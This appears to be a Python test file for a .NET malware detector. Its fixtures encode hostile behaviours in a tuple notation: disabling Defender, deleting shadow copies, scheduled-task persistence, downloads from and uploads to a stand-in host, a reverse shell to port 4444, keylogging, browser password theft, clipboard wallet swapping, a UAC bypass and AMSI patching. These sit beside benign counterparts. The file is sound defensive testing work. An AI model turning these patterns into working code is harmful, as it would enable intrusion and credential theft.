# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""What .NET programs do, read from their code (netcode.py). The programs are put together in memory by _netprog.py: they are only
read, never written to a disk or started. '~~' splits telling words so that no antivirus takes this file for what it describes."""
import random
import time
import unittest
from unittest import mock

from tests import _env  # noqa: F401
from tests._netprog import program
import coderules as C
import engine as E
import netcode as N

RUN = r'Software\Micro~~soft\Win~~dows\Current~~Version\Ru~~n'
POL = r'Software\Micro~~soft\Win~~dows\Current~~Version\Poli~~cies\System'
HOST = 'https://collect.example.invalid/in'
SELF = ('m', 'Assembly.get_Location', ('c', 'Assembly.GetExecutingAssembly'))
FOLDER = lambda n: ('c', 'Environment.GetFolderPath', n)
JOIN = lambda *x: ('c', 'Path.Combine', *x)


def reg(root, key, name, value, new=False):
    return ('m', 'RegistryKey.SetValue!', ('m', 'RegistryKey.CreateSubKey' if new else 'RegistryKey.OpenSubKey', ('f', 'Registry.' + root), key, 1), name, value)


BAD = {
    'task manager': {'Main': [reg('CurrentUser', POL, 'DisableTask~~Mgr', 1, True)]},
    'administrator prompt off': {'Main': [reg('LocalMachine', POL, 'Enable~~LUA', 0)]},
    'defender off': {'Main': [reg('LocalMachine', r'SOFT~~WARE\Poli~~cies\Micro~~soft\Windows Defen~~der', 'DisableAnti~~Spyware', 1, True)]},
    'defender off, through a helper': {'Set': [reg('LocalMachine', ('a', 0), ('a', 1), ('a', 2), True)],
                                       'Main': [('o', 'Set', r'SOFT~~WARE\Poli~~cies\Micro~~soft\Windows Defen~~der', 'DisableAnti~~Spyware', '1')]},
    'defender off, powershell': {'Main': [('let', 0, ('n', 'ProcessStartInfo')), ('m', 'ProcessStartInfo.set_FileName!', ('var', 0), 'power~~shell'),
                                          ('m', 'ProcessStartInfo.set_Arguments!', ('var', 0), 'Set-Mp~~Preference -DisableRealtime~~Monitoring $true'),
                                          ('m', 'ProcessStartInfo.set_CreateNoWindow!', ('var', 0), 1), ('c', 'Process.Start', ('var', 0))]},
    'backups deleted': {'Main': [('c', 'Process.Start', 'cmd.exe', ('c', 'String.Concat', '/c vss~~admin ', 'delete shad~~ows /all /quiet'))]},
    'copies itself and starts with Windows': {'Main': [
        ('let', 0, JOIN(FOLDER(26), 'svc.exe')), ('c', 'File.Copy!', SELF, ('var', 0), 1), reg('CurrentUser', RUN, 'Update', ('var', 0)), ('c', 'Process.Start', ('var', 0))]},
    'copies itself to the start-up folder': {'Main': [('c', 'File.Copy!', ('c', 'Application.get_ExecutablePath'), JOIN(FOLDER(7), 'svc.exe'), 1)]},
    'written into the start-up folder': {'Main': [('c', 'File.WriteAllBytes!', JOIN(FOLDER(7), 'svc.exe'), 0)]},
    'fetched into the start-up folder': {'Main': [('m', 'WebClient.DownloadFile!', ('n', 'WebClient'), HOST, JOIN(FOLDER(7), 'svc.exe'))]},
    'task out of the settings': {'.cctor': [('set', 'Name', 'Update~~Svc'), ('set', 'File', 'svc.exe')], 'Main': [
        ('c', 'Process.Start', 'schta~~sks', ('c', 'String.Format', '/create /f /sc onlogon /rl highest /tn "{0}" /tr "{1}"', ('get', 'Name'), JOIN(('c', 'Path.GetTempPath'), ('get', 'File'))))]},
    'spreads to USB': {'Main': [('let', 0, ('n', 'DriveInfo', 'E')), ('m', 'DriveInfo.get_DriveType', ('var', 0)),
                                ('c', 'File.Copy!', SELF, JOIN(('m', 'DriveInfo.get_Name', ('var', 0)), 'photos.exe'), 1)]},
    'fetches a program and starts it': {'Main': [('let', 0, JOIN(('c', 'Path.GetTempPath'), 'a.exe')), ('m', 'WebClient.DownloadFile!', ('n', 'WebClient'), HOST, ('var', 0)), ('c', 'Process.Start', ('var', 0))]},
    'fetches a program into memory': {'Main': [('let', 0, ('m', 'WebClient.DownloadData', ('n', 'WebClient'), HOST)), ('let', 1, ('c', 'Assembly.Load[]', ('var', 0))),
                                               ('m', 'MethodBase.Invoke', ('m', 'Assembly.get_EntryPoint', ('var', 1)), 0, 0)]},
    'hidden program in a text': {'Main': [('let', 1, ('c', 'Assembly.Load[]', ('c', 'Convert.FromBase64~~String', 'TVqQAAMAAAAEAAAA//8AALgAAAA'))), ('m', 'MethodBase.Invoke', ('m', 'Assembly.get_EntryPoint', ('var', 1)), 0, 0)]},
    'into another program': {'Main': [('p', 'Create~~ProcessA', 'x', 'y', 0, 0, 0, 4, 0, 0, 0, 0), ('p', 'ZwUnmapView~~OfSection', 0, 0), ('p', 'Virtual~~AllocEx', 0, 0, 0, 12288, 64),
                                      ('p', 'WriteProcess~~Memory', 0, 0, 0, 0, 0), ('p', 'SetThread~~Context', 0, 0), ('p', 'Resume~~Thread', 0)]},
    'machine code': {'Main': [('let', 0, ('p', 'Virtual~~Alloc', 0, 400, 12288, 64)), ('c', 'Marshal.Copy!', ('m', 'WebClient.DownloadData', ('n', 'WebClient'), HOST), 0, ('var', 0), 400),
                              ('p', 'Create~~Thread', 0, 0, ('var', 0), 0, 0, 0)]},
    'keys written down and sent': {'Hook': [('p', 'SetWindowsHook~~ExA', 13, 0, 0, 0)], 'Send': [('m', 'WebClient.UploadString', ('n', 'WebClient'), HOST, 'x')], 'Main': [('o', 'Hook'), ('p', 'GetForeground~~Window')]},
    'keys written down and sent, by polling': {'Main': [('p', 'GetAsyncKey~~State', 65), ('p', 'GetForeground~~Window'), ('m', 'SmtpClient.Send!', ('n', 'SmtpClient', 'mail.example.invalid'), 0)]},
    'passwords of the browser': {'Main': [('let', 0, JOIN(FOLDER(28), r'Google\Chrome\User Data\Default\Login~~ Data')), ('c', 'File.Copy!', ('var', 0), ('c', 'Path.GetTempFileName'), 1),
                                          ('c', 'ProtectedData.Un~~protect', 0, 0, 0)]},
    'passwords of many browsers': {'Main': [('set', 'All', ('row', r'\Google\Chrome\User Data', r'\Microsoft\Edge\User Data', r'\BraveSoftware\Brave-Browser\User Data')), ('p', 'CryptUn~~protectData', 0, 0, 0)], 'B': ['encry~~pted_key', 'Login~~ Data']},
    'wallet addresses in the clipboard': {'Main': [('c', 'Regex.IsMatch', ('c', 'Clipboard.GetText'), r'\b(bc1|[13])[a-zA-HJ-NP-Z0-9]{26,39}\b'), ('c', 'Clipboard.SetText!', '1BoatSLRHtKNngkdXEeobR76b53LETtpyT')]},
    'remote shell': {'Main': [('let', 1, ('n', 'TcpClient', '203.0.113.9', 4444)), ('let', 0, ('n', 'ProcessStartInfo', 'cmd.exe')), ('m', 'ProcessStartInfo.set_RedirectStandardInput!', ('var', 0), 1), ('c', 'Process.Start', ('var', 0))]},
    'around the administrator prompt': {'Main': [reg('CurrentUser', r'Software\Classes\ms-set~~tings\Sh~~ell\Open\command', 'Delegate~~Execute', '', True), reg('CurrentUser', r'Software\Classes\ms-set~~tings\Sh~~ell\Open\command', '', 'cmd.exe', True)]},
    'crashes Windows when it is ended': {'Main': [('p', 'RtlSetProcessIs~~Critical', 1, 0, 0)]},
    'blinds the antivirus': {'Main': [('let', 0, ('p', 'GetProcAddress', ('p', 'LoadLibraryA', 'am~~si.dll'), 'Amsi~~ScanBuffer')), ('p', 'Virtual~~Protect', ('var', 0), 6, 64, 0), ('c', 'Marshal.Copy!', 0, 0, ('var', 0), 6)]},
    'closes the tools of Windows': {'Main': [('c', 'Process.GetProcessesByName', 'Task~~mgr'), ('m', 'Process.Kill!', 0), ('c', 'Process.GetProcessesByName', 'Process~~Hacker'), ('m', 'Process.Kill!', 0)]},
}
OK = {
    'own setting': {'Main': [reg('CurrentUser', r'Software\MyApp', 'Theme', 'dark', True)]},
    'starts itself with Windows': {'Main': [reg('CurrentUser', RUN, 'MyApp', SELF)]},
    'a link in the start-up folder': {'Main': [('c', 'File.WriteAllText!', JOIN(FOLDER(7), 'MyApp.url'), 'URL=file:///C:/x')]},
    'opens a web page': {'Main': [('c', 'Process.Start', 'https://example.org/help')]},
    'opens a folder': {'Main': [('c', 'Process.Start', 'explorer.exe', '/select,"C:\\x\\a.txt"')]},
    'updates itself': {'Main': [('let', 0, JOIN(('c', 'Path.GetTempPath'), 'MyAppSetup.msi')), ('m', 'WebClient.DownloadFile!', ('n', 'WebClient'), 'https://example.org/MyAppSetup.msi', JOIN(FOLDER(28), 'MyApp', 'update.zip'))]},
    'plug-ins': {'Main': [('let', 1, ('c', 'Assembly.LoadFrom', 'plugin.dll')), ('m', 'MethodBase.Invoke', ('m', 'Type.GetMethod', ('var', 1), 'Start'), 0, 0)]},
    'libraries built in': {'Main': [('c', 'Assembly.Load[]', ('m', 'MemoryStream.ToArray', ('n', 'MemoryStream')))]},
    'hot key': {'Main': [('p', 'RegisterHotKey', 0, 1, 2, 65), ('p', 'GetForegroundWindow')]},
    'keeps a password': {'Main': [('c', 'ProtectedData.Protect', 0, 0, 0), ('c', 'ProtectedData.Un~~protect', 0, 0, 0)]},
    'copies text': {'Main': [('c', 'Clipboard.SetText!', 'hello'), ('c', 'Clipboard.GetText')]},
    'tool in a window': {'Main': [('let', 0, ('n', 'ProcessStartInfo', 'git', 'status')), ('m', 'ProcessStartInfo.set_RedirectStandardInput!', ('var', 0), 1), ('c', 'Process.Start', ('var', 0))]},
    'chat': {'Main': [('let', 1, ('n', 'TcpClient', 'chat.example.org', 6667))]},
    'screenshot': {'Main': [('m', 'Graphics.CopyFromScreen!', 0, 0, 0, 0, 0, 0)]},
    'backup to USB': {'Main': [('let', 0, ('n', 'DriveInfo', 'E')), ('m', 'DriveInfo.get_DriveType', ('var', 0)), ('c', 'File.Copy!', JOIN(FOLDER(5), 'a.doc'), JOIN(('m', 'DriveInfo.get_Name', ('var', 0)), 'a.doc'), 1)]},
    'closes itself first': {'Main': [('c', 'Process.GetProcessesByName', 'MyApp'), ('m', 'Process.Kill!', 0)]},
    'memory for data': {'Main': [('let', 0, ('p', 'Virtual~~Alloc', 0, 400, 4096, 4)), ('c', 'Marshal.Copy!', 0, 0, ('var', 0), 4), ('m', 'Delegate.DynamicInvoke', ('c', 'Marshal.GetDelegateForFunctionPointer', 0, 0), 0), ('c', 'Convert.FromBase64String', 'eA==eA==')]},
    'one setting of Windows': {'Main': [reg('CurrentUser', r'Software\Microsoft\Windows\CurrentVersion\Themes\Personalize', 'AppsUseLightTheme', 0)]},
}


def rate(methods, dll=False):
    n = 'sample.dll' if dll else 'sample.exe'
    r = E.new_result('C:\\x\\' + n)
    r['name'] = n
    with mock.patch.object(E, 'aegis_check'):                           # (so small a program tells the learned model nothing)
        E.analyze_blob(r, n, program(methods, dll), E.new_ctx(), 0)
        return E.finalize(r)


class WhatItDoes(unittest.TestCase):
    def test_harmful_programs_are_found(self):
        for name, methods in BAD.items():
            with self.subTest(name):
                self.assertNotEqual(rate(methods)['level'], 'low')

    def test_the_worst_are_high(self):
        for name, methods in BAD.items():
            if name.startswith(('administrator', 'defender', 'spreads', 'fetches a program into', 'hidden', 'into', 'machine', 'keys', 'passwords', 'remote', 'around', 'blinds')):
                with self.subTest(name):
                    self.assertIn(rate(methods)['level'], ('high', 'critical'))

    def test_everyday_programs_stay_low(self):
        for name, methods in OK.items():
            with self.subTest(name):
                r = rate(methods)
                self.assertEqual(r['level'], 'low', r['reasons'])

    def test_a_list_of_the_functions_of_windows_is_no_sign(self):
        names = ['Virtual~~AllocEx', 'WriteProcess~~Memory', 'SetThread~~Context', 'Create~~ProcessW', 'Create~~Thread', 'Virtual~~Protect'] + [f'Function{i}' for i in range(420)]
        self.assertEqual(rate({'All': [('p', n, 0) for n in names] + [('c', 'Marshal.Copy!', 0, 0, 0, 0)]}, dll=True)['level'], 'low')


class Read(unittest.TestCase):
    def commands(self, methods):
        return list(N.Program(program(methods)).read().commands)

    def test_text_is_followed_through_the_program(self):
        start = ('c', 'Process.Start', ('var', 0))
        for name, methods, want in (
                ('put together', {'Main': [('c', 'Process.Start', 'a.exe', ('c', 'String.Concat', '/x ', ('if', 'one', 'two')))]}, 'a.exe /x one'),
                ('a setting', {'.cctor': [('set', 'A', 'b.exe')], 'Main': [('c', 'Process.Start', ('get', 'A'))]}, 'b.exe'),
                ('given on', {'Run': [('c', 'Process.Start', ('a', 0), ('a', 1))], 'Main': [('o', 'Run', 'c.exe', '/y')]}, 'c.exe /y'),
                ('given back', {'Name': [('return', ('c', 'Path.Combine', FOLDER(26), 'd.exe'))], 'Main': [('c', 'Process.Start', ('o', 'Name'))]}, '%appdata%\\d.exe'),
                ('base64', {'Main': [('c', 'Process.Start', ('m', 'Encoding.GetString', ('c', 'Encoding.get_UTF8'), ('c', 'Convert.FromBase64String', 'ZXhhbXBsZS5leGU=')))]}, 'example.exe'),
                ('filled in', {'Main': [('c', 'Process.Start', 'e.exe', ('c', 'String.Format', '/a {1} {0}', ('row', 'x', 'y')))]}, 'e.exe /a y x'),
                ('never started, only made ready', {'Main': [('let', 0, ('n', 'ProcessStartInfo', 'f.exe', '-q'))]}, 'f.exe -q'),
                ('a setting of Windows', {'Main': [reg('CurrentUser', r'Software\My', 'A', 7)]}, 'reg add "hkcu\\Software\\My" /v A /d 7')):
            with self.subTest(name):
                self.assertIn(want, self.commands(methods))

    def test_what_is_no_dotnet_program_is_left_alone(self):
        for data in (b'', b'MZ', b'MZ' + b'\0' * 500, program({'Main': []})[:600]):
            self.assertIsNone(N.read(data))

    def test_damaged_programs_give_less_and_no_error(self):
        rnd = random.Random(7)
        whole = [program(m) for m in BAD.values()]
        for _ in range(1500):
            data = bytearray(rnd.choice(whole))
            for _ in range(rnd.choice((1, 3, 20))):
                data[rnd.randrange(len(data))] = rnd.choice((0, 1, 127, 128, 255, rnd.randrange(256)))
            p = N.read(bytes(data))
            if p:
                C.net_signs(p)

    def test_a_program_built_to_waste_time_does_not(self):
        chain = {f'm{i}': [('o', f'm{i + 1}', 'x', str(i)), ('o', f'm{i + 1}', ('a', 0), 'y')] for i in range(400)}
        chain['m400'] = [('c', 'Process.Start', ('a', 0), ('a', 1))]
        for methods, texts in ((chain, ()), ({f'f{i}': [('c', 'Process.Start', 'a' * 90, str(k * i)) for k in range(100)] for i in range(300)}, ()),
                               ({'Main': [('let', 0, 'x' * 1000)] + [('let', 0, ('c', 'String.Concat', ('var', 0), ('var', 0)))] * 3000 + [('c', 'Process.Start', ('var', 0))]}, ()),
                               ({'Main': [('c', 'Process.Start', 'x')]}, [f'assembly.load_by~~tes({i}' for i in range(40_000)]),
                               ({'Main': [('c', 'Process.Start', 'x')]}, [f'"task~~mgr" {i}' for i in range(60_000)])):
            data = program(methods, strings=texts)
            t = time.process_time()
            C.net_signs(N.read(data))
            self.assertLess(time.process_time() - t, 5)

    def test_the_small_methods_come_first(self):
        methods = {f'big{i}': [('c', 'Process.Start', 'a.exe', str(k)) for k in range(400)] for i in range(200)}
        methods['small'] = [reg('CurrentUser', POL, 'DisableTask~~Mgr', 1)]
        p = N.Program(program(methods)).read()
        self.assertTrue(p.part)
        self.assertTrue(any('reg add' in x for x in p.commands))


if __name__ == '__main__':
    unittest.main()
